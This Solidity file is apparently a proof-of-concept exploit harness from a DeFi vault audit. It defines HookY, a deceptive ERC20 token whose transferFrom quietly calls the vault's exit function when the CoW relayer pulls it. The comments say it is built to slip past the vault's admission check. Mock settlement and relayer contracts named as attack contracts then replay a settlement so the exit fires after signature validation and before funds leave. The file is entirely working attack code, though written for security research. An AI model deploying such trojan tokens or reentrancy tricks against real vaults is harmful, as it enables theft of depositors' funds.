// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// Self-contained helpers for the SINGLE-ORDER variant (compiled with standalone solc; not under contracts/).
//
// HookY is an ordinary, plain ERC20 (exact transfers, no fee, no rebase) EXCEPT that when the VaultRelayer pulls
// it with transferFrom, it first (once, if armed) calls vault.exit(...) and THEN moves the balance. Such a token
// passes the vault's buy-time admission (the transfer-probe simulation uses `transfer`, never a relayer
// `transferFrom`), so a manager can buy it as a risky holding. It needs no out-of-scope powers.
//
// AttackSettlementSingle models one honest CoW settlement of the vault's single risky-sale order: validate the
// ERC-1271 signature and write filledAmount (GPv2 computeTradeExecutions), pull the sell token through the
// relayer (transferFromAccounts) -- the pull fires HookY's hook, i.e. an exit AFTER the signature check and
// BEFORE the balance actually leaves the vault -- then pay USDC to the receiver (transferToAccounts).

interface IERC20s {
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IVaultSig2 {
    function isValidSignature(bytes32, bytes calldata) external view returns (bytes4);
}

contract HookY {
    string public name = "HookY";
    string public symbol = "HKY";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    address public relayer;
    address public vault;
    bytes public exitData;
    bool public armed;

    function mint(address to, uint256 a) external {
        totalSupply += a;
        balanceOf[to] += a;
    }

    function arm(address relayer_, address vault_, bytes calldata d) external {
        relayer = relayer_;
        vault = vault_;
        exitData = d;
        armed = true;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        _xfer(msg.sender, to, a);
        return true;
    }

    function transferFrom(address from, address to, uint256 a) external returns (bool) {
        // Relayer pull: run the armed exit BEFORE spending allowance / moving the balance.
        if (msg.sender == relayer && armed) {
            armed = false;
            (bool ok,) = vault.call(exitData);
            require(ok, "exit hook");
        }
        uint256 al = allowance[from][msg.sender];
        require(al >= a, "allowance");
        if (al != type(uint256).max) allowance[from][msg.sender] = al - a;
        _xfer(from, to, a);
        return true;
    }

    function _xfer(address f, address t, uint256 a) internal {
        require(balanceOf[f] >= a, "balance");
        balanceOf[f] -= a;
        balanceOf[t] += a;
    }
}

contract AttackSettlementSingle {
    address internal constant RELAYER = 0xC92E8bdf79f0507f65a392b0ab4667716BFE0110;
    bytes4 internal constant MAGIC = 0x1626ba7e;

    mapping(bytes32 => uint256) internal _filled;

    function filledAmount(bytes calldata orderUid) external view returns (uint256) {
        return _filled[keccak256(orderUid)];
    }

    function settle(
        address vault,
        bytes32 digest,
        bytes calldata uid,
        address token,
        uint256 amount,
        address usdc,
        uint256 proceeds
    ) external {
        require(IVaultSig2(vault).isValidSignature(digest, "") == MAGIC, "GPv2: invalid eip1271 signature");
        _filled[keccak256(uid)] = amount;
        AttackRelayerSingle(RELAYER).transferFromAccounts(token, vault, amount);
        require(IERC20s(usdc).transfer(vault, proceeds), "pay vault");
    }
}

contract AttackRelayerSingle {
    address internal constant SETTLEMENT = 0x9008D19f58AAbD9eD0D60971565AA8510560ab41;

    function transferFromAccounts(address token, address from, uint256 amount) external {
        require(msg.sender == SETTLEMENT, "GPv2: not settlement");
        require(IERC20s(token).transferFrom(from, SETTLEMENT, amount), "pull");
    }
}
